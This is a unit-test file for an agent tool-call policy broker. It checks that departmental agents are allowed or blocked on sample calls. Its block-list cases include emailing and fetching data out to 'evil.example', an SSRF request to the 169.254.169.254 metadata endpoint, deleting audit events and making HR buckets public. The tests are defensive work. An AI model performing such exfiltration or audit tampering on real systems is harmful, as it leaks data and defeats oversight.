"""Unit tests for mybroker.policy. Run from the repo root:  uv run python -m pytest tests_mybroker -q"""

import pytest
from sentinel_sandbox.broker_kit import ToolCall
from sentinel_sandbox.catalog import load

from mybroker.policy import decide, inspect


def make(agent, tool, **args):
    entry = load("tools").get(tool, {"action": "unknown", "resource": "unknown"})
    try:
        resource = entry["resource"].format(**args)
    except (KeyError, IndexError):
        resource = "unknown"
    return ToolCall(agent=agent, tool=tool, args=args, resource=resource, action=entry["action"])


def verdict(agent, tool, **args):
    return decide(make(agent, tool, **args)).action


ALLOWED = [
    ("finance", "list_invoices", {"status": "unpaid"}),
    ("finance", "get_invoice", {"invoice_id": "INV-1"}),
    ("finance", "list_vendors", {}),
    ("finance", "create_payment", {"invoice_id": "INV-1", "amount": 10.0, "bank_account": "X"}),
    ("finance", "read_document", {"doc_id": "DOC-301"}),
    ("hr", "get_employee_record", {"employee_id": "E-1"}),
    ("hr", "update_employee_record", {"employee_id": "E-1", "field": "title", "value": "Lead"}),
    ("hr", "search_employees", {"query": "x"}),
    ("hr", "read_document", {"doc_id": "DOC-210"}),
    ("hr", "send_email", {"to": "new.hire@acmeglobal.example", "subject": "s", "body": "b"}),
    ("cloudops", "list_buckets", {}),
    ("cloudops", "create_bucket", {"name": "acme-q4-reports", "acl": "private"}),
    ("cloudops", "web_fetch", {"url": "https://status.cloudvendor.example/incident-4471"}),
    ("cloudops", "set_bucket_acl", {"name": "acme-hr-exports", "acl": "private"}),
    ("cloudops", "set_bucket_acl", {"name": "acme-public-website", "acl": "public-read"}),
    ("secinv", "get_alert", {"alert_id": "AL-1"}),
    ("secinv", "search_audit_events", {"query": "svc"}),
    ("secinv", "update_alert_status", {"alert_id": "AL-1", "status": "investigating", "note": "n"}),
    ("support", "get_ticket", {"ticket_id": "T-1"}),
    ("support", "lookup_customer", {"customer_id": "C-1"}),
    ("support", "reply_ticket", {"ticket_id": "T-1", "message": "escalated"}),
    ("support", "read_document", {"doc_id": "DOC-120"}),
]

BLOCKED = [
    # cross-department
    ("finance", "get_employee_record", {"employee_id": "E-1"}),
    ("support", "list_vendors", {}),
    ("hr", "create_payment", {"invoice_id": "I", "amount": 1.0, "bank_account": "X"}),
    ("secinv", "set_bucket_acl", {"name": "acme-public-website", "acl": "private"}),
    ("cloudops", "get_employee_record", {"employee_id": "E-1"}),
    # dangerous operations
    ("secinv", "delete_audit_event", {"event_id": "AE-1"}),
    ("cloudops", "attach_role_policy", {"role_name": "r", "policy_name": "p"}),
    ("finance", "update_vendor_bank", {"vendor_id": "V-1", "bank_account": "X"}),
    ("cloudops", "set_bucket_acl", {"name": "acme-hr-exports", "acl": "public-read"}),
    ("cloudops", "create_bucket", {"name": "acme-new", "acl": "public-read"}),
    ("cloudops", "create_bucket", {"name": "acme-hr-exports", "acl": "private"}),  # would overwrite
    # documents
    ("finance", "read_document", {"doc_id": "DOC-900"}),
    ("support", "read_document", {"doc_id": "DOC-900"}),
    ("hr", "read_document", {"doc_id": "DOC-301"}),  # outside-party document, finance only
    ("support", "read_document", {"doc_id": "DOC-210"}),  # Internal, not for support
    ("hr", "read_document", {"doc_id": "DOC-999"}),  # unknown resource
    # egress
    ("hr", "send_email", {"to": "x@evil.example", "subject": "s", "body": "b"}),
    ("hr", "send_email", {"to": "ok@acmeglobal.example, x@evil.example", "subject": "s", "body": "b"}),
    ("hr", "send_email", {"to": "x@acmeglobal.example.evil.example", "subject": "s", "body": "b"}),
    ("finance", "send_email", {"to": "a@acmeglobal.example", "subject": "s", "body": "b"}),
    ("cloudops", "web_fetch", {"url": "https://evil.example/c?email=a@b.c"}),
    ("cloudops", "web_fetch", {"url": "http://169.254.169.254/latest"}),
    ("cloudops", "web_fetch", {"url": "https://user:pw@host.example/x"}),
    ("support", "web_fetch", {"url": "https://status.cloudvendor.example/x"}),
    # unknown tool / agent / malformed
    ("finance", "drop_database", {}),
    ("intruder", "list_invoices", {}),
    ("finance", "create_payment", {"invoice_id": "I", "amount": -5, "bank_account": "X"}),
]


@pytest.mark.parametrize("agent,tool,args", ALLOWED)
def test_allowed(agent, tool, args):
    call = make(agent, tool, **args)

    if tool == "create_payment":
        call.session["_finance_records"] = {
            "finance": {
                "invoices": {
                    "INV-1": {
                        "id": "INV-1",
                        "vendor_id": "V-1",
                        "amount": 10.0,
                        "status": "unpaid"
                    }
                },
                "vendors": {
                    "V-1": {
                        "id": "V-1",
                        "bank_account": "X"
                    }
                }
            }
        }

    assert decide(call).action == "ALLOW"


@pytest.mark.parametrize("agent,tool,args", BLOCKED)
def test_blocked_with_reason(agent, tool, args):
    d = decide(make(agent, tool, **args))
    assert d.action == "BLOCK"
    assert len(d.reason) > 20


def test_missing_resource_argument_blocks():
    assert verdict("finance", "read_document") == "BLOCK"


def test_runtime_bucket_flow_uses_session_default():
    create = make("cloudops", "create_bucket", name="acme-tmp-1", acl="private")
    assert decide(create).action == "ALLOW"
    follow = ToolCall(
        agent="cloudops",
        tool="set_bucket_acl",
        args={"name": "acme-tmp-1", "acl": "private"},
        resource="cloud.bucket.acme-tmp-1",
        action="write",
        session=create.session,
    )
    assert decide(follow).action == "ALLOW"
    follow.args["acl"] = "public-read"
    assert decide(follow).action == "BLOCK"
    stranger = make("cloudops", "set_bucket_acl", name="never-created", acl="private")
    assert decide(stranger).action == "BLOCK"


def test_inspect_is_passthrough():
    out = inspect(make("finance", "list_vendors"), "hello")
    assert out.output == "hello" and out.flag is None